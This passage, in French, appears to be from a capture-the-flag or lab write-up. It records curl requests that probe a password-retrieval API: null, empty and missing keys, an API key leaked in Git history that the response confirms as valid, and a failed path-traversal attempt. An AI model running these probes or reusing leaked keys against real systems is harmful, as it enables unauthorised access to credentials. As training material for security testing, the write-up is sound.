

### Tests sur l'endpoint API (comportement de la vérification de clé)

```
curl -X POST http://IP:8081/api/retrieve-d-password/admin -H "Content-Type: application/json" -d '{"key":null}'
```
→ 500 Internal Server Error (le serveur plante sur une valeur null
JSON - comportement différent d'une clé invalide classique).

```
curl -X POST http://IP:8081/api/retrieve-d-password/admin -H "Content-Type: application/json" -d '{"key":""}'
```
→ `Invalid API Key`

```
curl -X POST http://IP:8081/api/retrieve-d-password/admin -H "Content-Type: application/json" -d '{}'
```
→ `Invalid API Key`

Test avec la clé retrouvée dans l'historique Git, sur `admin` :

```
curl -X POST http://IP:8081/api/retrieve-d-password/admin -H "Content-Type: application/json" -d '{"key":"57db5c001c802fc4be25afb02cff9bf8"}'
```
→ `Invalid Username` (la clé est donc correcte sinon le serveur
aurait répondu "Invalid API Key" mais `admin` n'est pas un
utilisateur valide).

Tentative de traversal sur le paramètre `uname` (piste explorée, sans succès) :

```
curl -X POST "http://IP:8081/api/retrieve-d-password/../admin" -H "Content-Type: application/json" -d '{"key":"NULL"}'
```
→ 404 Not Found (pas d'exploitation possible par ce biais).